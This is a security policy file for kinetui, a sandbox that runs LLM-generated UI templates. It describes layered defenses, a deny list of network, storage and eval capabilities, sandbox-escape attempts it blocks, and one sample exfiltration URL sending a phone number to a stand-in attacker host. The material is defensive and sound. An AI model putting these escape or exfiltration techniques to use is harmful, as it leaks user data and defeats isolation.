# Security Policy

## Defense-in-Depth Sandbox Model

KinetUI (`kinetui`) executes LLM-generated interactive templates using seven independent security layers:

1. **Strict Component Catalog Allowlist** (`src/shared/catalog.ts`, `src/compiler/compile.ts`, `src/runtime/mdx-eval.ts`):
   Unknown tags (such as `<script>`, `<iframe>`, raw `<img>`), unknown props, mismatched literal types, and invalid enum tokens are stripped consistently in both `compile` and `mdx` modes.
2. **AST Security Linter Integrated into Stream Compilation** (`src/runtime/safe-expr.ts`, `src/compiler/compile.ts`, `src/compiler/prepare-mdx.ts`, `src/sdk/validate.ts`):
   Both `validateMdx()` and the live streaming compiler (`compileDil` / `prepareMdx`) parse every expression and statement into an AST and reject forbidden capabilities (`import()`, `delete`, arbitrary `new`, `.constructor`, `.__proto__`, `.prototype`, `fetch`, `XMLHttpRequest`, `WebSocket`, `WebTransport`, `EventSource`, `BroadcastChannel`, `postMessage`, `self`, `window`, `globalThis`, `document`, `navigator`, `location`, `localStorage`, `sessionStorage`, `indexedDB`, `eval`, `Function`, `Proxy`, `Reflect`, `process`).
3. **Zero-`eval` Capability-Isolated Expression Interpreter** (`src/runtime/safe-expr.ts`, `src/runtime/runtime.ts`):
   Runtime expressions and compiled programs execute inside a pure TypeScript AST interpreter — **never via `eval` or `new Function`**.
   - Host pages **do not need `'unsafe-eval'`** in their `Content-Security-Policy`, and validation/compilation runs natively inside Cloudflare Workers V8 isolates.
   - Only functions explicitly registered in an internal `WeakSet` (`SAFE_CALLABLES`) can ever be invoked. Synchronous anti-DoS quotas enforce a 25,000-step budget, max call depth (`64`), max string length (`100,000`), max array length (`10,000`), and nested-quantifier ReDoS rejection — and neither `WatchdogStepError` nor `SafeSecurityError` can be swallowed by user `try / catch`.
4. **Prototype-Chain Locked Web Worker & Private Host Channel** (`src/runtime/lockdown.ts`, `src/runtime/worker.ts`, `src/runtime/host.ts`):
   The Worker captures its genuine host `postMessage` binding in a private module closure before sealing network, storage, timer, and `postMessage` properties as `{ value: undefined, writable: false, configurable: false }` across the entire `WorkerGlobalScope` prototype chain (defeating `delete self.fetch`, `Object.getPrototypeOf(self).fetch`, and forged `{ type: "action" }` messages). Multiple surfaces multiplex over a single shared Worker with a post-handshake 800 ms hardware watchdog and automatic `fallbackMarkdown` degradation.
5. **User-Gesture Action Gate, Allowlists & Persistent Idempotency** (`src/runtime/runtime.ts`, `src/sdk/client.ts`):
   `GenUI.*` host actions are blocked during initial and streaming renders (`inUserDispatch === false`), ensuring actions like `issueNewTurn` or `openUrl` can only fire inside genuine user-triggered event handlers (`onClick`, `onSubmit`), and `openUrl` rejects unsafe schemes (`javascript:`, `data:`, `vbscript:`). Optional `ActionCatalog` and `QueryCatalog` enforce strict name allowlists and parameter schemas before host callbacks run; `idempotencyKey` blocks duplicate executions across both `pending` and persisted `ok` states.
6. **`strict-bindings` Media URL Policy & Sensitive State Redaction** (`src/renderer/renderer.ts`, `src/sdk/prompt.ts`):
   - By default (`urlPolicy.allowedMediaOrigins = "strict-bindings"`), `<image>`, `<video>`, and `<audio>` only load relative same-origin paths, safe `data:image/*` URIs, or exact URL strings present verbatim in authoritative server `bindings` / `componentResults` — blocking silent data exfiltration via fabricated external image URLs (`"https://evil.example/img?d=" + order.phone`).
   - State bound to `<input type="password">` or `<input sensitive>` is automatically redacted from `getState()`, `stateAdapter` persistence, and `<genui_state_snapshots>`. Snapshots include only user-modified (dirty) keys and Unicode-escape `<`, `>`, and `&` to prevent `</genui_state_snapshots>` prompt-injection breakouts.
7. **Isolated `<AppBlock>` Escape Hatch** (`src/renderer/renderer.ts`, `public/iui-sandbox.html`):
   `<AppBlock>` blocks `location.href` / `window.open` / `<meta http-equiv="refresh">` / network APIs statically and renders inside an opaque-origin `<iframe sandbox="allow-scripts" referrerpolicy="no-referrer">` backed by `/iui-sandbox.html` (or `srcdoc` fallback) with `CSP: default-src 'none'; connect-src 'none'; form-action 'none'; base-uri 'none'`, working cleanly even when the host page enforces strict `script-src 'self'`.

## Host Responsibilities

Host applications integrating `kinetui` are responsible for:
- Configuring `urlPolicy.allowedMediaOrigins` explicitly if LLM-authored external image hosts (beyond authoritative tool bindings) are desired.
- Serving strong HTTP `Content-Security-Policy` headers on production deployments (`script-src 'self'; frame-src 'self'`, plus the dedicated sandbox CSP on `/iui-sandbox.html`).
- Enforcing authorization and confirmation checks in `onAction` before executing state-mutating business operations.

## Reporting a Vulnerability

If you discover a sandbox escape, XSS vector, or security vulnerability, **please do not open a public GitHub issue**.

Instead:
- Use GitHub's **Security Advisories** ("Report a vulnerability") tab on this repository, or
- Contact the repository maintainer directly with reproduction steps and minimal MDX/DIL input.

We aim to acknowledge reports within 48 hours and provide a fix promptly.
